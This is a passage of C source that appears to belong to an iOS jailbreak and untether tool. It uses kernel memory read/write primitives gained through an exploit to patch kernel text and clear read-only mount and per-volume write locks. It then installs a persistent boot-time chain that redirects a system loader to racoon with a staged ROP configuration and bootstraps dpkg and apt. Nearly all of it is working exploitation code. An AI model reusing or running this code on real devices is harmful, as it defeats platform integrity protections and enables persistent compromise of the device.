                for (ssize_t i = 0; i < rn; i++) if (b[i] == '\n' || b[i] == '\r') b[i] = ' ';
                snprintf(l, sizeof l, "statecheck: log %s: %.700s", de->d_name, b);
                tf_mlog(l);
                n++;
            }
            closedir(d);
        }
        tf_mlog("statecheck: done; holding 15s");
    }
    sleep(15);
    while (1) sleep(1);
#endif
#if TESSERA_READCHECK
    g_netlog_on = 1;
    {
        char l[260];
        /* hash the three files that decide tar compatibility + trigger */
        const char *paths[] = {
            "/usr/libexec/wifiFirmwareLoaderLegacy",
            "/usr/sbin/racoon",
            "/etc/racoon/racoon.conf",
            "/var/root/procyon/backup/wifiFirmwareLoaderLegacy",
        };
        for (unsigned pi = 0; pi < sizeof paths / sizeof paths[0]; pi++) {
            char hx[65];
            int hr = tf_sha256_path(paths[pi], hx);
            snprintf(l, sizeof l, "readcheck: sha %s rc=%d %s", paths[pi], hr, hr == 0 ? hx : "-");
            tf_mlog(l);
        }
        /* launchd jobs that can launch the loader / racoon */
        const char *plists[] = {
            "/System/Library/LaunchDaemons/com.apple.wifiFirmwareLoaderLegacy.plist",
            "/System/Library/LaunchDaemons/com.apple.racoon.plist",
            "/System/Library/LaunchDaemons/com.apple.IPSec.plist",
            "/System/Library/LaunchDaemons/com.apple.ipsec.plist",
        };
        for (unsigned pi = 0; pi < sizeof plists / sizeof plists[0]; pi++) {
            int fd = open(plists[pi], O_RDONLY);
            if (fd < 0) {
                snprintf(l, sizeof l, "readcheck: plist %s missing errno=%d", plists[pi], errno);
                tf_mlog(l);
                continue;
            }
            char b[1600]; ssize_t n = read(fd, b, sizeof b - 1);
            close(fd);
            if (n < 0) n = 0;
            b[n] = 0;
            for (ssize_t i = 0; i < n; i++)
                if (b[i] == '\n' || b[i] == '\r' || b[i] == '\t') b[i] = ' ';
            snprintf(l, sizeof l, "readcheck: plist %s: %.900s", plists[pi], b);
            tf_mlog(l);
        }
        tf_mlog("readcheck: done; holding 15s");
    }
    sleep(15);
    while (1) sleep(1);
#endif
#if TESSERA_PATCHCHECK
    g_netlog_on = 1;
    {
        char l[240];
        uint32_t ksp = kslide_of(kb);
        uint32_t m0 = 0, m4 = 0, mp = 0, pe = 0, am = 0, sb = 0;
        kread32(tp, kb, 0x80cca184u, &m0);
        kread32(tp, kb, 0x80cca188u, &m4);
        kread32(tp, kb, 0x801030e0u, &mp);
        kread32(tp, kb, 0x807ea040u, &am);
        kread32(tp, kb, 0x80391428u, &sb);
        kvread32(tp, ksp + 0x80454a68u, &pe);
        snprintf(l, sizeof l,
                 "patchcheck: mapForIO=%08x %08x mount@e0=%08x peic=%08x amfi=%08x ichd=%08x",
                 m0, m4, mp, pe, am, sb);
        tf_mlog(l);
    }
    tf_mlog("patchcheck: done; holding 12s");
    sleep(12);
    while (1) sleep(1);
#endif
#if TESSERA_LWVMFIX
    tf_mlog("lwvmfix: begin (pre-mount, netlog off)");
    tf_lwvm_fix((uint32_t)tp);
    tf_mlog("lwvmfix: pre-mount done");
    {
        char lp[160];
        uint32_t ksp = kslide_of(kb);
        uint32_t cfg = 0;
        if (kvread32(tp, ksp + 0x80454a68u, &cfg) == 0) {
            snprintf(lp, sizeof lp, "peic: config=0x%08x bit0=%u", cfg, cfg & 1u);
            tf_mlog(lp);
            if ((cfg & 1u) == 0) {
                uint32_t now = 0;
                int wr = kvwrite32(tp, ksp + 0x80454a68u, cfg | 1u);
                kvread32(tp, ksp + 0x80454a68u, &now);
                snprintf(lp, sizeof lp, "peic: SET bit0 w=%d config=0x%08x->0x%08x", wr, cfg, now);
                tf_mlog(lp);
            }
        } else {
            snprintf(lp, sizeof lp, "peic: config unreadable");
            tf_mlog(lp);
        }
    }
    {
        char lb[200];
        uint32_t ksb = kslide_of(kb);
        uint32_t bp = 0;
        if (kvread32(tp, ksb + 0x80454b18u, &bp) == 0 && bp >= 0x80000000u) {
            unsigned char ab[96];
            memset(ab, 0, sizeof ab);
            size_t got = kread(bp + 0x38, ab, sizeof ab);
            char txt[130]; size_t o = 0;
            for (size_t i = 0; i < sizeof ab && o < sizeof txt - 1; i++) {
                unsigned char c = ab[i];
                txt[o++] = (c >= 32 && c < 127) ? (char)c : '.';
            }
            txt[o] = 0;
            snprintf(lb, sizeof lb, "bootargs ptr=0x%x got=%zu '%s'", bp, got, txt);
        } else snprintf(lb, sizeof lb, "bootargs ptr=0x%x unreadable", bp);
        tf_mlog(lb);
    }
#endif
#if TESSERA_TEXTPATCH
    {
        char l[200];
        uint32_t ks = kslide_of(kb);
        kern_return_t p1 = mach_vm_protect(tp, (mach_vm_address_t)(ks + 0x80cca000u),
                                           0x1000, 0, 7);
        kern_return_t p2 = mach_vm_protect(tp, (mach_vm_address_t)(ks + 0x80103000u),
                                           0x1000, 0, 7);
        snprintf(l, sizeof l, "textpatch: protect prelink=0x%x ktext=0x%x slide=0x%x",
                 p1, p2, ks);
        tf_mlog(l);
        if (p1 == KERN_SUCCESS) {
            int w1 = kwrite32(tp, kb, P_MAPFORIO + 4, 0xbf00bf00u);
            int w2 = kwrite32(tp, kb, P_MAPFORIO, 0xbf002000u);
            uint32_t r0 = 0, r4 = 0;
            kread32(tp, kb, P_MAPFORIO, &r0);
            kread32(tp, kb, P_MAPFORIO + 4, &r4);
            snprintf(l, sizeof l, "textpatch: mapForIO w=%d/%d now=%08x %08x", w1, w2, r0, r4);
            tf_mlog(l);
        } else {
            tf_mlog("textpatch: prelinked text is not protectable; data route required");
        }
    }
#endif
#if TESSERA_CHAINPROBE
    tf_mlog("chainprobe: begin");
    tf_chainprobe((uint32_t)tp);
    tf_mlog("chainprobe: done; holding 15s");
    sleep(15);
    while (1) sleep(1);
#endif

    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char dir[512];
    snprintf(dir, sizeof dir, "%stessera", tmp);
    if (mkdir(dir, 0755) != 0 && errno != EEXIST) return tf_fail(-2, "stage-mkdir");
    tf_mark("stage", "pre");
    struct tf_stage st;
    int r = tf_stage_payload(dir, &st);
    if (r != 0) return tf_fail(r, "stage-payload");
    tf_mark("stage", "post");
    tf_mlog("phase stage: all payload files verified");

    tf_mark("mount", "pre");
#if TESSERA_NOMOUNT
    /* The rootfs is already mounted (read-only).  mount(2) with the LwVM
       lock cleared does real writes and does not return inside the
       exploit's ~30 s window, so skip it: take hfsmp from the root mount
       struct and clear the two read-only flags in memory, then issue one
       journaled write. */
    {
        uint32_t hm = 0;
        if (kvread32(tp, mp + 0x8b4, &hm) != 0 || hm < 0x80000000u)
            return tf_fail(-9, "nomount-hfsmp");
        hfsmp = hm;
    }
    {
        char l[220];
        uint32_t hf = 0, mf = 0, hf2 = 0, mf2 = 0;
        kvread32(tp, hfsmp + 0x00, &hf);
        kvread32(tp, mp + 0x38, &mf);
        kvwrite32(tp, hfsmp + 0x00, hf & ~0x1u);   /* HFS_READ_ONLY */
        kvwrite32(tp, mp + 0x38, mf & ~0x1u);      /* MNT_RDONLY */
        kvread32(tp, hfsmp + 0x00, &hf2);
        kvread32(tp, mp + 0x38, &mf2);
        snprintf(l, sizeof l, "nomount: hfs_flags 0x%x->0x%x mnt_flag 0x%x->0x%x",
                 hf, hf2, mf, mf2);
        tf_mlog(l);
    }
#else
    r = tf_mount_upgrade(tp, kb, mp, &hfsmp);
    if (r != 0) return tf_fail(r, "mount-upgrade");
#endif
    uint32_t sig = 0, J = 0;
    kvread32(tp, hfsmp + 0xb0, &sig);
    kvread32(tp, hfsmp + 0x3bc, &J);
    {
        char l[180];
        snprintf(l, sizeof l, "hfs validate: hfsmp=0x%x sig=0x%04x journal=0x%x",
                 hfsmp, sig & 0xffffu, J);
        tf_mlog(l);
    }
    if ((sig & 0xffffu) != 0x482bu || J < 0x80000000u)
        return tf_fail(-7, "hfs-validate");
    tf_mark("mount", "post");

#if TESSERA_UNTETHER || TESSERA_SITE
#if TESSERA_SITE
    {
        char l[360];
        int ec = -1, r;
        /* 1. stage0 (only on a clean rootfs) */
        if (access("/usr/bin/dpkg", X_OK) != 0) {
            int ue0 = g_untar_errors, uf0 = g_untar_fsync_errors;
            g_untar_skip_boot_links = 1;
            int er = extract_tgz(st.stage0, "");
            g_untar_skip_boot_links = 0;
            snprintf(l, sizeof l, "site: stage0 rc=%d errs=%d fsync=%d dpkg=%d",
                     er, g_untar_errors - ue0, g_untar_fsync_errors - uf0,
                     access("/usr/bin/dpkg", X_OK) == 0);
            tf_mlog(l);
            if (er != 0 || access("/usr/bin/dpkg", X_OK) != 0) return tf_fail(-20, "site-stage0");
        } else tf_mlog("site: dpkg already installed; skipping stage0");
        /* 2. dpkg requires launchctl on PATH */
        if (access("/bin/launchctl", F_OK) != 0) {
            int fd = open("/bin/launchctl", O_CREAT | O_WRONLY | O_TRUNC, 0755);
            if (fd >= 0) { ssize_t w = write(fd, "#!/bin/sh\nexit 0\n", 17); (void)w; fsync(fd); close(fd); }
            chmod("/bin/launchctl", 0755);
            tf_mlog("site: launchctl stub written");
        }
        /* 3. debs, in the dependency order proven on device */
        {
            const char *lg = "/var/root/tessera_site.log";
            unlink(lg);
            int ig = tf_deb_index("gnupg_1.4.8-4_iphoneos-arm.deb");
            int ib = tf_deb_index("berkeleydb_4.6.21-5_iphoneos-arm.deb");
            int il = tf_deb_index("apt7-lib_0.7.25.3-14_iphoneos-arm.deb");
            int ik = tf_deb_index("apt7-key_0.7.25.3-3_iphoneos-arm.deb");
            int ia = tf_deb_index("apt7_0.7.25.3-9_iphoneos-arm.deb");
            int ibf = tf_deb_index("com.breakfast.app_1.1.0_iphoneos-arm.deb");
            int iu = tf_deb_index("uikittools_1.1.12_iphoneos-arm.deb");
            if (ig < 0 || ib < 0 || il < 0 || ik < 0 || ia < 0 || ibf < 0 || iu < 0)
                return tf_fail(-21, "site-deb-index");
            char *a1[] = { "/usr/bin/dpkg", "-i", st.debs[ig], st.debs[ib], NULL };
            r = tf_run(a1, lg, &ec);
            snprintf(l, sizeof l, "site: dpkg A r=%d exit=%d", r, ec);
            tf_mlog(l);
            if (r == 0 && (ec == 0 || ec == 1)) {
                char *a2[] = { "/usr/bin/dpkg", "-i", st.debs[il], st.debs[ik], st.debs[ia], NULL };
                r = tf_run(a2, lg, &ec);
                snprintf(l, sizeof l, "site: dpkg B r=%d exit=%d", r, ec);
                tf_mlog(l);
            }
            if (access("/usr/bin/apt-get", X_OK) == 0) {
                char *a3[] = { "/usr/bin/dpkg", "-i", "--force-depends", st.debs[iu], NULL };
                r = tf_run(a3, lg, &ec);
                snprintf(l, sizeof l, "site: dpkg uikittools r=%d exit=%d", r, ec);
                tf_mlog(l);
                char *a4[] = { "/usr/bin/dpkg", "-i", st.debs[ibf], NULL };
                r = tf_run(a4, lg, &ec);
                snprintf(l, sizeof l, "site: dpkg breakfast r=%d exit=%d", r, ec);
                tf_mlog(l);
                if (access("/usr/bin/uicache", X_OK) == 0) {
                    char *a5[] = { "/usr/bin/uicache", NULL };
                    r = tf_run(a5, lg, &ec);
                    snprintf(l, sizeof l, "site: uicache r=%d exit=%d", r, ec);
                    tf_mlog(l);
                }
            }
            tf_logtail("site", lg, 700);
        }
        tf_mlog("site: bootstrap done; installing untether");
    }
#endif
    /* Rootfs writes work.  Replicate procyon's install() properly:
       the untether boot code requires the ORIGINAL loader at
       /usr/libexec/wifiFirmwareLoaderLegacy_orig (it swaps the namecache
       and runs it), and the original launchd disabled list at
       /var/db/com.apple.xpc.launchd/disabled_orig.plist.  The raw tar only
       has the symlinks and replacements, so create the _orig files from the
       tar's own stock backup copies first. */
    tf_mark("untether", "pre");
    {
        char lu[240];
        int ue0 = g_untar_errors, uf0 = g_untar_fsync_errors;
        /* BEFORE extraction: preserve the current stock loader and stock
           launchd disabled list as the _orig files the untether's boot code
           swaps to and runs.  On a clean restore these paths are stock. */
        {
            struct stat sb;
            int in = -1, out = -1;
            if (lstat("/usr/libexec/wifiFirmwareLoaderLegacy", &sb) == 0 &&
                S_ISREG(sb.st_mode) &&
                access("/usr/libexec/wifiFirmwareLoaderLegacy_orig", F_OK) != 0 &&
                (in = open("/usr/libexec/wifiFirmwareLoaderLegacy", O_RDONLY)) >= 0 &&
                (out = open("/usr/libexec/wifiFirmwareLoaderLegacy_orig",
                            O_CREAT | O_WRONLY | O_TRUNC, 0755)) >= 0) {
                char b[16384]; ssize_t n; int bad = 0;
                while ((n = read(in, b, sizeof b)) > 0)
                    if (write(out, b, (size_t)n) != n) { bad = 1; break; }
                fsync(out);
                fchmod(out, sb.st_mode & 07777);
                fchown(out, 0, 0);
                close(out); close(in);
                snprintf(lu, sizeof lu, "untether: pre _orig loader bad=%d mode=%o", bad, sb.st_mode & 07777);
                tf_mlog(lu);
            } else {
                if (in >= 0) close(in);
                if (out >= 0) close(out);
                tf_mlog("untether: pre _orig loader skipped (not regular or already present)");
            }
            if (access("/var/db/com.apple.xpc.launchd/disabled_orig.plist", F_OK) != 0 &&
                (in = open("/var/db/com.apple.xpc.launchd/disabled.plist", O_RDONLY)) >= 0 &&
                (out = open("/var/db/com.apple.xpc.launchd/disabled_orig.plist",
                            O_CREAT | O_WRONLY | O_TRUNC, 0400)) >= 0) {
                char b[4096]; ssize_t n; int bad = 0;
                while ((n = read(in, b, sizeof b)) > 0)
                    if (write(out, b, (size_t)n) != n) { bad = 1; break; }
                fsync(out);
                fchmod(out, 0400);
                fchown(out, 0, 0);
                close(out); close(in);
                snprintf(lu, sizeof lu, "untether: pre disabled_orig bad=%d", bad);
                tf_mlog(lu);
            } else {
                if (in >= 0) close(in);
                if (out >= 0) close(out);
            }
        }

        g_untar_skip_danger = 0;
        g_untar_skip_boot_links = 0;
        r = extract_tgz(st.procyon, "/");
        snprintf(lu, sizeof lu, "untether: extract rc=%d errs=%d fsync=%d",
                 r, g_untar_errors - ue0, g_untar_fsync_errors - uf0);
        tf_mlog(lu);

        /* 1. original loader at _orig */
        if (access("/usr/libexec/wifiFirmwareLoaderLegacy_orig", F_OK) != 0) {
            const char *src =
                access("/var/root/procyon/backup/wifiFirmwareLoaderLegacy", F_OK) == 0
                    ? "/var/root/procyon/backup/wifiFirmwareLoaderLegacy"
                    : "/usr/libexec/wifiFirmwareLoaderLegacy";
            int in = open(src, O_RDONLY);
            int out = (in >= 0)
                ? open("/usr/libexec/wifiFirmwareLoaderLegacy_orig",
                       O_CREAT | O_WRONLY | O_TRUNC, 0755) : -1;
            if (in >= 0 && out >= 0) {
                char b[16384]; ssize_t n; int bad = 0;
                while ((n = read(in, b, sizeof b)) > 0)
                    if (write(out, b, (size_t)n) != n) { bad = 1; break; }
                fsync(out);
                if (out >= 0) close(out);
                if (in >= 0) close(in);
                snprintf(lu, sizeof lu, "untether: _orig loader from %s bad=%d", src, bad);
            } else {
                if (in >= 0) close(in);
                if (out >= 0) close(out);
                snprintf(lu, sizeof lu, "untether: _orig loader open failed errno=%d", errno);
            }
            tf_mlog(lu);
        }

        /* 2. loader path must be the racoon symlink */
        if (!tf_link_is("/usr/libexec/wifiFirmwareLoaderLegacy", "/usr/sbin/racoon")) {
            unlink("/usr/libexec/wifiFirmwareLoaderLegacy");
            int lr = symlink("/usr/sbin/racoon", "/usr/libexec/wifiFirmwareLoaderLegacy");
            snprintf(lu, sizeof lu, "untether: loader symlink rc=%d errno=%d", lr, errno);
            tf_mlog(lu);
        } else tf_mlog("untether: loader symlink already correct");

        /* 3. racoon.conf must point at the stage1 part */
        if (!tf_link_is("/etc/racoon/racoon.conf", "/var/root/procyon/stage1/part1.conf")) {
            unlink("/etc/racoon/racoon.conf");
            int lr = symlink("/var/root/procyon/stage1/part1.conf", "/etc/racoon/racoon.conf");
            snprintf(lu, sizeof lu, "untether: racoon.conf symlink rc=%d errno=%d", lr, errno);
            tf_mlog(lu);
        } else tf_mlog("untether: racoon.conf symlink already correct");

        /* gen_stage2 writes /etc/racoon/stage2 and the stage1 ROP opens it;
           the tar carries the same 0x80000 blob at /var/root/procyon/stage2.
           Without this the ROP's open fails and racoon just respawns. */
        if (access("/etc/racoon/stage2", F_OK) != 0) {
            int cr = tf_copy_path("/var/root/procyon/stage2",
                                  "/etc/racoon/stage2", 0777);
            struct stat s2;
            long sz = (stat("/etc/racoon/stage2", &s2) == 0) ? (long)s2.st_size : -1;
            snprintf(lu, sizeof lu, "untether: stage2 copy rc=%d size=0x%lx", cr, sz);
            tf_mlog(lu);
        } else tf_mlog("untether: /etc/racoon/stage2 already present");

        /* Daybreak: on a clean bootstrap-less rootfs /bin/launchctl and
           /usr/bin/killall may not exist, so procyon's replacement
           disabled.plist would disable SpringBoard/backboardd with no way
           to re-enable them (headless Apple logo).  Keep the STOCK list
           live for this boot; disabled_orig already holds a copy of it. */
        {
            const char *so = "/var/db/com.apple.xpc.launchd/disabled_orig.plist";
            const char *dd = "/var/db/com.apple.xpc.launchd/disabled.plist";
            const char *tmp = "/var/db/com.apple.xpc.launchd/disabled.tmp";
            struct stat a1, a2;
            int ok1 = stat(so, &a1) == 0;
            int ok2 = stat(dd, &a2) == 0;
            /* The untether swaps these two names at boot, so a direct copy can
               truncate the file onto itself (n=92: size 0).  Compare by inode
               and size, write through a temp file, then rename over the name. */
            int same = ok1 && ok2 && a1.st_ino == a2.st_ino && a1.st_size == a2.st_size;
            int need = ok1 && a1.st_size > 0 && !same && (!ok2 || a2.st_size != a1.st_size);
            if (need) {
                int in = open(so, O_RDONLY);
                int cr = -1;
                if (in >= 0) {
                    char b[8192];
                    ssize_t n = read(in, b, sizeof b);
                    close(in);
                    if (n > 0) {
                        int out = open(tmp, O_CREAT | O_WRONLY | O_TRUNC, 0400);
                        if (out >= 0) {
                            ssize_t w = write(out, b, (size_t)n);
                            fsync(out);
                            close(out);
                            if (w == n && rename(tmp, dd) == 0) cr = 0;
                        }
                    }
                }
                snprintf(lu, sizeof lu, "untether: stock disabled.plist restored rc=%d", cr);
                tf_mlog(lu);
            } else {
                snprintf(lu, sizeof lu, "untether: disabled.plist left as-is (same=%d size=%ld)",
                         same, ok2 ? (long)a2.st_size : -1L);
                tf_mlog(lu);
            }
        }

        /* 4. original disabled list at disabled_orig.plist */
        if (access("/var/db/com.apple.xpc.launchd/disabled_orig.plist", F_OK) != 0) {
            const char *src =
                access("/var/root/procyon/backup/disabled.plist", F_OK) == 0
                    ? "/var/root/procyon/backup/disabled.plist"
                    : "/var/db/com.apple.xpc.launchd/disabled.plist";
            int in = open(src, O_RDONLY);
            int out = (in >= 0)
                ? open("/var/db/com.apple.xpc.launchd/disabled_orig.plist",
                       O_CREAT | O_WRONLY | O_TRUNC, 0400) : -1;
            if (in >= 0 && out >= 0) {
                char b[4096]; ssize_t n; int bad = 0;
                while ((n = read(in, b, sizeof b)) > 0)
                    if (write(out, b, (size_t)n) != n) { bad = 1; break; }
                fsync(out);
                if (out >= 0) close(out);
                if (in >= 0) close(in);
                chmod("/var/db/com.apple.xpc.launchd/disabled_orig.plist", 0400);
                snprintf(lu, sizeof lu, "untether: disabled_orig from %s bad=%d", src, bad);
            } else {
                if (in >= 0) close(in);
                if (out >= 0) close(out);
                snprintf(lu, sizeof lu, "untether: disabled_orig open failed errno=%d", errno);
            }
            tf_mlog(lu);
        }

        sync();
        snprintf(lu, sizeof lu,
                 "untether: verify orig_loader=%d orig_disabled=%d loader_link=%d conf_link=%d stage1=%d stage2=%d stage3=%d",
                 access("/usr/libexec/wifiFirmwareLoaderLegacy_orig", F_OK) == 0,
                 access("/var/db/com.apple.xpc.launchd/disabled_orig.plist", F_OK) == 0,
                 tf_link_is("/usr/libexec/wifiFirmwareLoaderLegacy", "/usr/sbin/racoon"),
                 tf_link_is("/etc/racoon/racoon.conf", "/var/root/procyon/stage1/part1.conf"),
                 access("/var/root/procyon/stage1/part1.conf", F_OK) == 0,
                 access("/var/root/procyon/stage2", F_OK) == 0,
                 access("/var/root/procyon/stage3.bin", F_OK) == 0);
        tf_mlog(lu);
        {
            struct stat s2;
            long sz = (stat("/etc/racoon/stage2", &s2) == 0) ? (long)s2.st_size : -1;
            char h2[65], h3[65];
            int r2 = tf_sha256_path("/etc/racoon/stage2", h2);
            int r3 = tf_sha256_path("/var/root/procyon/stage3.bin", h3);
            snprintf(lu, sizeof lu,
                     "untether: stage2path=%d size=0x%lx (want 0x80000) sha2ok=%d stage3shaok=%d",
                     access("/etc/racoon/stage2", F_OK) == 0, sz,
                     r2 == 0 && strcmp(h2, "2af216651b4efab2ce62f630054cd9df0abcd5c76ace821ae695f3299b68e20b") == 0,
                     r3 == 0 && strcmp(h3, "62ffef0e699bfe15e52de9f3062ccd59d0c56b7f98a62f13e7224535b4bfdee4") == 0);
            tf_mlog(lu);
            snprintf(lu, sizeof lu, "untether: tools launchctl=%d killall=%d stock_disabled_size=%ld",
                     access("/bin/launchctl", F_OK) == 0,
                     access("/usr/bin/killall", F_OK) == 0,
                     (stat("/var/db/com.apple.xpc.launchd/disabled.plist", &s2) == 0) ? (long)s2.st_size : -1);
            tf_mlog(lu);
        }
    }
    tf_mark("untether", "post");
    tf_mlog("untether: installed; holding 10s then rebooting");
    sleep(10);
    reboot(0);
    while (1) sleep(1);
#endif

    /* The mount succeeded with the write lock still set (its writes were
       refused quickly).  Enable the UDP log channel only now: socket traffic
       in the exploit's corrupted IPC space is what made mount(2) hang in
       n=74/76/79.  Then clear the LwVM per-partition write lock and probe
       whether the prelinked text page can be made RW (maxprot=3). */
    g_netlog_on = 1;
    tf_mlog("netlog: udp on");
    {
        char l2[160];
        uint32_t ks = kslide_of(kb);
        kern_return_t pp = mach_vm_protect(tp, (mach_vm_address_t)(ks + 0x80cca000u),
                                           0x1000, 0, 3);
        snprintf(l2, sizeof l2, "protect rw: prelink=0x%x", pp);
        tf_mlog(l2);
    }

#if TESSERA_JPROBE
    {
        char l[320];
        struct tf_journal_state js;
        uint32_t devvp = 0, extents = 0, catalog = 0, alloc = 0, attr = 0, jvp = 0;
        uint32_t ksj = kslide_of(kb);
        tf_mark("jprobe", "pre");
        tf_read_journal(tp, hfsmp, &js);
        tf_journal_state_log("jprobe", "state", &js);

        /* The object the mounted device actually writes through: read the
           IOMediaBSDClient minor slot from the HFS devvp's dev_t.  This is
           the live media, independent of any IOKit enumeration guess. */
#if TESSERA_JDIAG
        dev_open_log(tp, hfsmp, ksj, "jprobe");
        {
            struct tf_dev_open ds;
            if (dev_open_state(tp, hfsmp, ksj, &ds) == 0 && ds.media >= 0x80000000u) {
                unsigned char mb[0x120];
                memset(mb, 0, sizeof mb);
                if (kread(ds.media, mb, sizeof mb) == (size_t)sizeof mb) {
                    uint32_t vt = 0, xp = 0, sl = 0, sh = 0;
                    memcpy(&vt, mb, 4);
                    memcpy(&xp, mb + 0x54, 4);
                    memcpy(&sl, mb + 0x68, 4);
                    memcpy(&sh, mb + 0x6c, 4);
                    snprintf(l, sizeof l,
                             "live media: p=0x%x vt=0x%08x exp=0x%08x sz=0x%08x%08x mw=%u level=0x%x",
                             ds.media, vt, xp, sh, sl, ds.media_writable, ds.media_level);
                    tf_mlog(l);
                    for (int row = 0; row < 0x120; row += 16) {
                        snprintf(l, sizeof l,
                                 "live media %02x: %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x",
                                 row, mb[row],mb[row+1],mb[row+2],mb[row+3],
                                 mb[row+4],mb[row+5],mb[row+6],mb[row+7],
                                 mb[row+8],mb[row+9],mb[row+10],mb[row+11],
                                 mb[row+12],mb[row+13],mb[row+14],mb[row+15]);
                        tf_mlog(l);
                    }
                } else tf_mlog("live media: read short");
                if (ds.media_writable == 0) {
                    unsigned char one = 1;
                    size_t wr = kwrite((kptr_t)(ds.media + 0x5d), &one, 1);
                    uint32_t now = 0;
                    kvread32(tp, ds.media + 0x5c, &now);
                    snprintf(l, sizeof l, "live media UNLOCK write=%zu dword=0x%08x b=%u",
                             wr, now, (now >> 8) & 0xffu);
                    tf_mlog(l);
                    tf_mark("live-media", "unlocked");
                }

                /* Identity + provider chain of the LIVE media.  LwVMMedia /
                   LightweightVolumeManager would put the LwVM filter in the
                   rootfs path; plain IOMedia would rule it out.  Every level
                   is dumped so a per-volume 0/1 policy byte can be located
                   and contrasted with the writable /var chain later. */
                {
                    io_iterator_t it = 0;
                    io_service_t svc = 0;
                    if (IOServiceGetMatchingServices(kIOMasterPortDefault,
                            IOServiceMatching("IOMedia"), &it) == KERN_SUCCESS) {
                        io_service_t m;
                        while ((m = IOIteratorNext(it))) {
                            uintptr_t pk = find_port(m, task_self_addr());
                            if (pk >= 0x80000000u &&
                                (uint32_t)kread_uintptr(pk + 0x48) == ds.media) {
                                svc = m;        /* keep the reference */
                                break;
                            }
                            IOObjectRelease(m);
                        }
                        IOObjectRelease(it);
                    }
                    if (!svc) {
                        tf_mlog("chain: live media has no service handle");
                    } else {
                        io_service_t cur = svc;
                        for (int d = 0; d < 6 && cur; d++) {
                            char cls[128], nm[128];
                            memset(cls, 0, sizeof cls);
                            memset(nm, 0, sizeof nm);
                            IOObjectGetClass(cur, cls);
                            IORegistryEntryGetName(cur, nm);
                            uint32_t obj = 0;
                            uintptr_t pk = find_port(cur, task_self_addr());
                            if (pk >= 0x80000000u)
                                obj = (uint32_t)kread_uintptr(pk + 0x48);
                            snprintf(l, sizeof l, "chain %d: cls='%s' name='%s' h=0x%x obj=0x%x",
                                     d, cls, nm, cur, obj);
                            tf_mlog(l);
                            if (obj >= 0x80000000u) {
                                unsigned char cb[0x100];
                                memset(cb, 0, sizeof cb);
                                if (kread(obj, cb, sizeof cb) == (size_t)sizeof cb) {
                                    for (int row = 0; row < 0x100; row += 16) {
                                        snprintf(l, sizeof l,
                                                 "chain %d %02x: %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x",
                                                 d, row, cb[row],cb[row+1],cb[row+2],cb[row+3],
                                                 cb[row+4],cb[row+5],cb[row+6],cb[row+7],
                                                 cb[row+8],cb[row+9],cb[row+10],cb[row+11],
                                                 cb[row+12],cb[row+13],cb[row+14],cb[row+15]);
                                        tf_mlog(l);
                                    }
                                } else tf_mlog("chain: object read short");
                                if (strstr(cls, "Volume") || strstr(cls, "LwVM") ||
                                    strstr(cls, "Partition")) {
                                    uint32_t vo = 0;
                                    if (kvread32(tp, obj + 0x104, &vo) == 0 &&
                                        vo >= 0x80000000u) {
                                        unsigned char vb[0x80];
                                        memset(vb, 0, sizeof vb);
                                        if (kread(vo, vb, sizeof vb) == (size_t)sizeof vb) {
                                            snprintf(l, sizeof l,
                                                     "chain %d +104 vol=0x%x vt=0x%08x b20=%u",
                                                     d, vo, *(uint32_t *)vb, vb[0x20]);
                                            tf_mlog(l);
                                            for (int row = 0; row < 0x80; row += 16) {
                                                snprintf(l, sizeof l,
                                                         "vol %d %02x: %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x %02x%02x%02x%02x",
                                                         d, row, vb[row],vb[row+1],vb[row+2],vb[row+3],
                                                         vb[row+4],vb[row+5],vb[row+6],vb[row+7],
                                                         vb[row+8],vb[row+9],vb[row+10],vb[row+11],
                                                         vb[row+12],vb[row+13],vb[row+14],vb[row+15]);
                                                tf_mlog(l);
                                            }
                                        }
                                    } else {
                                        snprintf(l, sizeof l, "chain %d +104 unreadable", d);
                                        tf_mlog(l);
                                    }
                                }
                            }
                            io_service_t par = 0;
                            kern_return_t gr = IORegistryEntryGetParentEntry(cur, "IOService", &par);
                            IOObjectRelease(cur);
                            cur = 0;
                            if (gr != KERN_SUCCESS) break;
                            cur = par;
                        }
                        if (cur) IOObjectRelease(cur);
                    }
                }
            }
        }

#endif

        /* GLM: free experiments.  mach_vm_protect on kernel text is a clean
           kern_return_t in every outcome (no fault path), so it tells us
           whether a text patch is possible at all without risking a panic.
           VM_PROT_READ|WRITE|EXEC = 7. */
        {
            kern_return_t p1 = mach_vm_protect(tp, (mach_vm_address_t)(ksj + 0x80cca000u),
                                               0x1000, 0, 7);
            kern_return_t p2 = mach_vm_protect(tp, (mach_vm_address_t)(ksj + 0x80103000u),
                                               0x1000, 0, 7);
            snprintf(l, sizeof l, "protect: prelink=0x%x ktext=0x%x", p1, p2);
            tf_mlog(l);
        }

        /* No kx_call here: on this device the kernel-call trap enters the
           function but never returns (kx_init succeeds, the first kx_call
           hangs - the full build hung in tf_ensure_writer the same way).
           Trigger the kernel's own HFS journal commit through the normal
           VFS path instead: create, write, fsync, sync.  This is exactly the
           path the install uses, and it needs no kernel calls. */
        unlink("/usr/.tessera-jprobe");
        int jfd = open("/usr/.tessera-jprobe", O_CREAT | O_WRONLY | O_TRUNC, 0644);
        int jerr = errno;
        int jwr = -1;
        if (jfd >= 0) {
            jwr = (int)write(jfd, "jprobe\n", 7);
            jerr = errno;
            fsync(jfd);
            close(jfd);
        }
        snprintf(l, sizeof l, "jprobe file: fd=%d write=%d errno=%d", jfd, jwr, jerr);
        tf_mlog(l);
        sync();
        tf_read_journal(tp, hfsmp, &js);
        tf_journal_state_log("jprobe", "after-sync", &js);
        if (js.header >= 0x80000000u) {
            uint32_t h = js.header, slo = 0, shi = 0, elo = 0, ehi = 0, csum = 0, seq = 0;
            kvread32(tp, h + 0x08, &slo); kvread32(tp, h + 0x0c, &shi);
            kvread32(tp, h + 0x10, &elo); kvread32(tp, h + 0x14, &ehi);
            kvread32(tp, h + 0x24, &csum); kvread32(tp, h + 0x2c, &seq);
            snprintf(l, sizeof l,
                     "jprobe jhdr after-sync: start=0x%x%08x end=0x%x%08x csum=0x%x seq=0x%x",
                     shi, slo, ehi, elo, csum, seq);
            tf_mlog(l);
        }
        tf_mlog("jprobe: file+sync done, holding 20s for the log, then rebooting");
        tf_mark("jprobe", "post");
        tf_mlog("JPROBE done: holding 20s");
        kx_term();
        sleep(20);
        reboot(0);
        while (1) sleep(1);
    }
#endif

